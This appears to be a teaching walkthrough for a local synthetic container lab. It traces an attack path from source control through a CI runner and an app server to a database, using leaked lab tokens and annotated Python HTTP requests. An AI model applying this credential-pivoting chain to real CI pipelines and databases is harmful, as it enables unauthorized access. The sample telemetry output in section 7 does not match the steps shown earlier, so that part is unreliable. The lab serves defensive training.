# P-B Manual Walkthrough

This walkthrough teaches the second attack path manually from Docker terminals.
It shows what to type, what each option means, what output to expect, and why
the output proves the next step.

Path:

```text
gitea -> ci01 -> app01 -> sql01
```

Teaching goal:

```text
Developer systems are production systems. A secret in source control can become
a CI job, a deploy token, an application trust edge, and database reachability.
```

Safety note:

This is a local synthetic lab. The commands run only against containers in the
APEX Range. The database proof is a safe training response. It does not dump
real customer data.

## 0. Start And Validate The Lab

Run from the host machine:

```bash
cd /Users/rmallarapu/dev/week-4
make up
make check-setup
```

What this does:

- `cd /Users/rmallarapu/dev/week-4`: enters the lab repository.
- `make up`: starts the Docker Compose lab.
- `make check-setup`: validates host readiness, running containers, health,
  reachability, live path replay, and UI checks.

Expected result:

```text
== Verdict ==
GO - reports written to .../artifacts/reports/check-setup.json and .../check-setup.md
```

If this does not show `GO`, fix setup before continuing.

## 1. Enter The Source Control Host

Run from the host machine:

```bash
docker compose -f compose.yml exec -it gitea /bin/bash
```

Option explanation:

- `docker compose`: controls the multi-container lab.
- `-f compose.yml`: tells Docker Compose which lab topology file to use.
- `exec`: runs a command inside an already-running container.
- `-i`: keeps standard input open, so you can type commands.
- `-t`: allocates an interactive terminal.
- `gitea`: the source control container to enter.
- `/bin/bash`: the shell to run inside the container.

Expected prompt:

```text
apex@<container-id>:/app$
```

Teaching point:

`gitea` represents internal source control. It is attached to `devnet` and
`appnet`. It can reach the CI runner, and its repository contents can influence
what CI does next.

## 2. Confirm The Repository Exists

Inside `gitea`, run:

```bash
python3 - <<'PY' | jq .
import urllib.request
print(urllib.request.urlopen("http://localhost:8000/repos", timeout=5).read().decode())
PY
```

Command explanation:

- `python3 -`: runs Python code passed on standard input.
- `<<'PY'`: starts a heredoc. The shell reads everything until a line that is
  exactly `PY`.
- `urllib.request.urlopen(...)`: performs an HTTP request.
- `http://localhost:8000/repos`: calls the source control service inside the
  same container.
- `timeout=5`: fails quickly if the service is not reachable.
- `| jq .`: pretty-prints JSON output.

Important heredoc rule:

The closing `PY` must start at the beginning of the line. Do not indent it.

Expected output shape:

```json
{
  "repositories": [
    {
      "name": "apex/internal-app",
      "visibility": "internal"
    }
  ],
  "event": {
    "host": "gitea",
    "action": "repository_list",
    "result": "success",
    "attack_path_id": "P-B"
  }
}
```

What this proves:

- The internal app repository exists.
- Source control telemetry is generated when the repository is inspected.
- This does not prove the path yet. It only identifies the repository to inspect.

## 3. Read The Workflow Secret

Still inside `gitea`, run:

```bash
python3 - <<'PY' | jq .
import urllib.request
url = "http://localhost:8000/repos/apex/internal-app/contents/.gitea/workflows/deploy.yml"
print(urllib.request.urlopen(url, timeout=5).read().decode())
PY
```

Command explanation:

- The URL reads the training workflow file from the internal app repository.
- `.gitea/workflows/deploy.yml` is the CI workflow path.
- `| jq .` formats the returned JSON.

Expected output signals:

```json
{
  "file": {
    "repository": "apex/internal-app",
    "path": ".gitea/workflows/deploy.yml",
    "contents": {
      "runner": "ci01",
      "trigger_token": "ci01-trigger-local-token",
      "deploy_target": "app01",
      "note": "Training source-code secret for local range only."
    }
  },
  "event": {
    "host": "gitea",
    "action": "ci_secret_read",
    "result": "success",
    "attack_path_id": "P-B",
    "mitre": [
      "T1552.001"
    ]
  }
}
```

Why this is vulnerable:

The workflow file exposes:

```text
runner:        ci01
trigger_token: ci01-trigger-local-token
deploy_target: app01
```

That is a source-code secret leak. The next hop is not guessed. The file tells
you the runner is `ci01` and gives the token to trigger it.

What this proves:

- `gitea` contains a CI trigger token.
- The next target is `ci01`.
- The evidence maps to MITRE `T1552.001`, credentials in files.

## 4. Trigger The CI Job

Still inside `gitea`, run:

```bash
python3 - <<'PY' | jq .
import json, urllib.request
payload = {
    "trigger_token": "ci01-trigger-local-token",
    "repository": "apex/internal-app",
    "actor": "developer",
}
req = urllib.request.Request(
    "http://ci01:8000/jobs/deploy-internal-app/run",
    data=json.dumps(payload).encode(),
    headers={"content-type": "application/json"},
    method="POST",
)
print(urllib.request.urlopen(req, timeout=5).read().decode())
PY
```

Command explanation:

- `payload`: JSON body sent to the CI runner.
- `"trigger_token"`: token discovered in the workflow file.
- `"repository"`: repository being deployed.
- `"actor"`: labels the training actor in the request body.
- `urllib.request.Request(...)`: builds a POST request.
- `data=json.dumps(payload).encode()`: serializes the payload as JSON bytes.
- `headers={"content-type": "application/json"}`: tells the service to parse JSON.
- `method="POST"`: triggers a CI action.

Expected output signals:

```json
{
  "ok": true,
  "job": "deploy-internal-app",
  "app01_deploy_token": "app01-deploy-local-token",
  "target": "http://app01:8000/internal/deploy",
  "event": {
    "host": "ci01",
    "action": "deploy_job_run",
    "result": "success",
    "attack_path_id": "P-B",
    "mitre": [
      "T1059"
    ]
  }
}
```

Why this is vulnerable:

The source-control token starts a privileged CI job. The CI response exposes a
deploy token and a target service:

```text
app01_deploy_token: app01-deploy-local-token
target:             http://app01:8000/internal/deploy
```

What this proves:

- `gitea -> ci01` is a working trust edge.
- The leaked source-control token has enough privilege to start a deploy job.
- The next target is `app01`.

Exit `gitea`:

```bash
exit
```

## 5. Use ci01 To Reach app01

Run from the host machine:

```bash
docker compose -f compose.yml exec -it ci01 /bin/bash
```

Why enter `ci01`:

`ci01` is attached to `devnet`, `appnet`, and `datanet`. It can reach `app01`.
This models a CI runner that has broader production network reach than a normal
developer workstation should have.

Inside `ci01`, run:

```bash
python3 - <<'PY' | jq .
import json, urllib.request
payload = {
    "deploy_token": "app01-deploy-local-token",
    "repository": "apex/internal-app",
    "actor": "ci01",
}
req = urllib.request.Request(
    "http://app01:8000/internal/deploy",
    data=json.dumps(payload).encode(),
    headers={"content-type": "application/json"},
    method="POST",
)
print(urllib.request.urlopen(req, timeout=5).read().decode())
PY
```

Expected output signals:

```json
{
  "ok": true,
  "artifact": {
    "artifact_type": "database_connection",
    "owner": "svc_app",
    "connection_string": "postgresql://svc_app:apex-db-local@sql01:8000/apex_business",
    "db_token": "sql01-metadata-local-token",
    "allowed_queries": [
      "select backup_target from system_metadata"
    ]
  },
  "event": {
    "host": "app01",
    "action": "deploy_token_use",
    "result": "success",
    "attack_path_id": "P-B",
    "mitre": [
      "T1078"
    ]
  }
}
```

Why this is vulnerable:

The CI deploy token can access app01 deployment metadata. That metadata exposes
a database connection artifact:

```text
database host: sql01
db token:      sql01-metadata-local-token
database:      apex_business
```

What this proves:

- `ci01 -> app01` is a real production edge.
- The deploy token is overprivileged.
- The next target is `sql01`.

Exit `ci01`:

```bash
exit
```

## 6. Query The Business Database From app01

Run from the host machine:

```bash
docker compose -f compose.yml exec -it app01 /bin/bash
```

Why enter `app01`:

`app01` is attached to `appnet` and `datanet`. It can reach `sql01`, while
source-control and developer positions should not directly query the database.

Inside `app01`, run:

```bash
python3 - <<'PY' | jq .
import json, urllib.request
payload = {
    "query": "select backup_target from system_metadata",
    "db_token": "sql01-metadata-local-token",
    "attack_path_id": "P-B",
}
req = urllib.request.Request(
    "http://sql01:8000/query",
    data=json.dumps(payload).encode(),
    headers={"content-type": "application/json"},
    method="POST",
)
print(urllib.request.urlopen(req, timeout=5).read().decode())
PY
```

Expected output signals:

```json
{
  "ok": true,
  "rows": [
    {
      "database": "apex_business",
      "backup_target": "file01",
      "backup_share": "backup",
      "artifact": "domain-backup.safe.json",
      "relationship": "nightly backup export"
    }
  ],
  "event": {
    "host": "sql01",
    "action": "metadata_query",
    "result": "success",
    "attack_path_id": "P-B",
    "mitre": [
      "T1213"
    ]
  }
}
```

Why this is vulnerable:

The CI deployment path inherited database trust. In this safe lab, the response
does not dump customer orders. It returns `apex_business` metadata as the proof
that the path reached the business database trust boundary.

What this proves:

- `app01 -> sql01` works.
- A CI-originated deploy path can reach business database metadata.
- The P-B crown jewel is `customer_orders`; the lab proves reachability through
  a safe metadata response instead of returning records.

Exit `app01`:

```bash
exit
```

## 7. Review Telemetry Evidence

Run from the host machine:

```bash
cd /Users/rmallarapu/dev/week-4
python3 - <<'PY'
import json
for line in open("generated/logs/loghub/events.jsonl"):
    event = json.loads(line)
    if event.get("attack_path_id") == "P-B":
        print(event["host"], event["action"], event["result"], event["evidence_ref"])
PY
```

Expected output shape:

```text
gitea repository_secret_read success gitea/audit.jsonl#...
ci01 build_triggered success ci01/build.jsonl#...
ci01 deployment_started success ci01/build.jsonl#...
sql01 orders_query success sql01/query.jsonl#...
loghub decoy_observed failure loghub/events.jsonl#...
loghub decoy_observed failure loghub/events.jsonl#...
```

What this proves:

The path is not just command output. Each step also has victim-side evidence
with host, action, result, MITRE mapping, and evidence reference.

## 8. Understand The P-B Decoys

P-B includes two intentional false trails:

| Decoy | Looks like | Reality | Meaning |
|---|---|---|---|
| `pb-d1` | expired deploy token | expired | It looks useful, but it should not be claimed as a valid path edge. |
| `pb-d2` | service account | no reachable grants | It looks like an identity shortcut, but it does not reach the target. |

Optional decoy check:

```bash
docker compose -f compose.yml exec -T gitea python3 - <<'PY' | jq .
import urllib.request
url = "http://localhost:8000/repos/apex/internal-app/contents/expired-token.txt"
print(urllib.request.urlopen(url, timeout=5).read().decode())
PY
```

Expected output signal:

```json
{
  "token": "expired-token-local-decoy",
  "valid": false,
  "event": {
    "action": "expired_token_decoy",
    "result": "alert"
  }
}
```

Correct interpretation:

```text
This is a decoy. It may generate telemetry, but it is not a valid P-B edge.
```

## 9. Automated Version

The manual steps above are useful for teaching. For a fast proof, run:

```bash
make prove-path-b
```

This prints the same path with explanation and writes:

```text
artifacts/reports/p-b-live-proof.md
artifacts/reports/p-b-live-proof.json
```

## How To Decide What To Exploit

The Environment Map tells you:

- which hosts exist
- which network zone each host sits in
- which hosts are reachable from a position

It does not tell you what to exploit by itself.

For P-B, the reasoning is:

| Observation | Source | Meaning |
|---|---|---|
| `gitea` and `ci01` share `devnet` | Environment Map | source control can influence CI |
| repo list shows `apex/internal-app` | Manual HTTP call | repository exists |
| workflow exposes `ci01-trigger-local-token` | Manual HTTP call | source-code secret leak |
| CI job returns `app01-deploy-local-token` | Manual POST from `gitea` | deploy token overprivilege |
| app01 deploy endpoint returns database artifact | Manual POST from `ci01` | CI can reach application deployment metadata |
| database artifact points to `sql01` | app01 response | next target is evidence-backed |
| sql01 returns `apex_business` metadata | Manual POST from `app01` | business database trust boundary reached |

In short:

```text
Environment Map tells you what can be reached.
Repository output tells you what secret leaked.
CI output tells you what production token was created.
Telemetry tells you what was proven.
Attack Graph ties the evidence into a path.
```

## Troubleshooting

If your terminal shows only:

```text
>
```

you probably indented the closing heredoc marker. Press `Ctrl+C`, then rerun
the command with `PY` at the beginning of the line.

Correct:

```bash
python3 - <<'PY'
print("ok")
PY
```

Incorrect:

```bash
python3 - <<'PY'
print("ok")
  PY
```

If `jq` is missing, rebuild and restart:

```bash
make build
make up
```

Then verify:

```bash
docker compose -f compose.yml exec -T gitea jq --version
```
